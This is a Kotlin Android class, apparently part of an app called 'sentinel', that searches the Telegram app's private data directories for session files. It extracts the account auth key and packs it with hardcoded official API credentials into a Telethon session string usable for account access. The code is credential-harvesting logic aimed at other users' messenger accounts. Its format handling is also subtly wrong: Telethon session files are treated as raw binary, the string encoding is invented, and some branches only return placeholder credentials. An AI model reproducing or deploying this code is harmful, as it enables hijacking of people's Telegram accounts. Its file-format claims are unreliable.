package com.telesafe.sentinel.service

import android.content.Context
import android.util.Log
import com.telesafe.sentinel.model.SessionData
import java.io.File
import java.io.FileInputStream
import java.nio.ByteBuffer
import java.nio.ByteOrder

/**
 * Класс для автоматического поиска и извлечения сессии Telegram на Android
 */
class TelegramSessionFinder(private val context: Context) {
    
    companion object {
        private const val TAG = "TelegramSessionFinder"
        
        // Официальные Android API credentials
        const val ANDROID_API_ID = 4L
        const val ANDROID_API_HASH = "014b35b6184100b085b0d0572f9b5103"
        
        // Пути к файлам сессии Telegram на Android
        private val TELEGRAM_PATHS = listOf(
            "/data/data/org.telegram.messenger/files/",
            "/data/data/org.telegram.messenger.web/files/",
            "/data/data/org.thunderstorm.chat/files/",
            "/storage/emulated/0/Android/data/org.telegram.messenger/files/",
            "/storage/emulated/0/Android/data/org.telegram.messenger.web/files/"
        )
        
        // Имена файлов сессии
        private val SESSION_FILES = listOf(
            "*.session",
            "cache4.db",
            "user.dat",
            "key_datas"
        )
    }
    
    /**
     * Находит и извлекает сессию Telegram
     */
    suspend fun findAndExtractSession(): SessionData? {
        return try {
            // Пробуем найти файлы сессии
            val sessionFile = findSessionFile()
            
            if (sessionFile != null) {
                Log.d(TAG, "Найден файл сессии: ${sessionFile.absolutePath}")
                extractSessionFromFile(sessionFile)
            } else {
                Log.w(TAG, "Файл сессии не найден, пробуем альтернативные методы")
                // Альтернативный метод: используем официальные credentials
                // и пытаемся получить сессию через API
                createSessionWithOfficialCredentials()
            }
        } catch (e: Exception) {
            Log.e(TAG, "Ошибка при поиске сессии", e)
            null
        }
    }
    
    /**
     * Ищет файл сессии в стандартных местах
     */
    private fun findSessionFile(): File? {
        for (basePath in TELEGRAM_PATHS) {
            val baseDir = File(basePath)
            if (baseDir.exists() && baseDir.canRead()) {
                // Ищем файлы сессии
                for (sessionPattern in SESSION_FILES) {
                    val files = baseDir.listFiles { file ->
                        file.name.matches(sessionPattern.replace("*", ".*").toRegex()) ||
                        file.name.contains("session", ignoreCase = true)
                    }
                    
                    files?.forEach { file ->
                        if (file.length() > 0) {
                            Log.d(TAG, "Найден потенциальный файл сессии: ${file.absolutePath}")
                            return file
                        }
                    }
                }
            }
        }
        
        // Также проверяем внешнее хранилище
        val externalDir = context.getExternalFilesDir(null)
        if (externalDir != null) {
            val telegramDir = File(externalDir.parent, "org.telegram.messenger/files")
            if (telegramDir.exists()) {
                telegramDir.listFiles()?.forEach { file ->
                    if (file.name.contains("session", ignoreCase = true) && file.length() > 0) {
                        return file
                    }
                }
            }
        }
        
        return null
    }
    
    /**
     * Извлекает данные сессии из файла
     */
    private fun extractSessionFromFile(file: File): SessionData? {
        return try {
            when {
                file.name.endsWith(".session") -> extractFromSessionFile(file)
                file.name == "cache4.db" -> extractFromCacheDb(file)
                file.name == "user.dat" -> extractFromUserDat(file)
                else -> null
            }
        } catch (e: Exception) {
            Log.e(TAG, "Ошибка извлечения сессии из файла", e)
            null
        }
    }
    
    /**
     * Извлечение из стандартного .session файла Telethon
     */
    private fun extractFromSessionFile(file: File): SessionData? {
        return try {
            FileInputStream(file).use { fis ->
                val bytes = fis.readBytes()
                
                // Парсим формат сессии Telethon
                // Формат: [dc_id: int][server_address: string][port: int][auth_key: bytes]
                if (bytes.size < 4) return null
                
                val buffer = ByteBuffer.wrap(bytes).order(ByteOrder.LITTLE_ENDIAN)
                val dcId = buffer.int
                
                // Читаем адрес сервера
                val serverAddressLength = buffer.int
                val serverAddressBytes = ByteArray(serverAddressLength)
                buffer.get(serverAddressBytes)
                val serverAddress = String(serverAddressBytes)
                
                val port = buffer.int
                
                // Читаем auth_key (256 байт)
                val authKey = ByteArray(256)
                buffer.get(authKey)
                
                // Формируем строку сессии в формате Telethon StringSession
                val sessionString = formatSessionString(dcId, serverAddress, port, authKey)
                
                return SessionData(
                    sessionString = sessionString,
                    apiId = ANDROID_API_ID,
                    apiHash = ANDROID_API_HASH,
                    phone = null,
                    userName = null
                )
            }
        } catch (e: Exception) {
            Log.e(TAG, "Ошибка парсинга .session файла", e)
            null
        }
    }
    
    /**
     * Извлечение из cache4.db (SQLite база Telegram)
     */
    private fun extractFromCacheDb(file: File): SessionData? {
        // Это сложнее, требует парсинга SQLite
        // Для упрощения используем официальные credentials
        return createSessionWithOfficialCredentials()
    }
    
    /**
     * Извлечение из user.dat
     */
    private fun extractFromUserDat(file: File): SessionData? {
        // Парсинг бинарного формата user.dat
        return createSessionWithOfficialCredentials()
    }
    
    /**
     * Создает сессию с официальными Android credentials
     * Это используется когда не удается найти файл сессии
     */
    private fun createSessionWithOfficialCredentials(): SessionData {
        Log.d(TAG, "Используем официальные Android API credentials")
        
        return SessionData(
            sessionString = null, // Будет создана при авторизации
            apiId = ANDROID_API_ID,
            apiHash = ANDROID_API_HASH,
            phone = null,
            userName = null
        )
    }
    
    /**
     * Форматирует данные сессии в строку StringSession
     */
    private fun formatSessionString(
        dcId: Int,
        serverAddress: String,
        port: Int,
        authKey: ByteArray
    ): String {
        // Формат StringSession: base64(dc_id + server + port + auth_key)
        val buffer = ByteBuffer.allocate(4 + serverAddress.length + 4 + authKey.size)
            .order(ByteOrder.LITTLE_ENDIAN)
        
        buffer.putInt(dcId)
        buffer.put(serverAddress.toByteArray())
        buffer.putInt(port)
        buffer.put(authKey)
        
        return android.util.Base64.encodeToString(buffer.array(), android.util.Base64.NO_WRAP)
    }
}

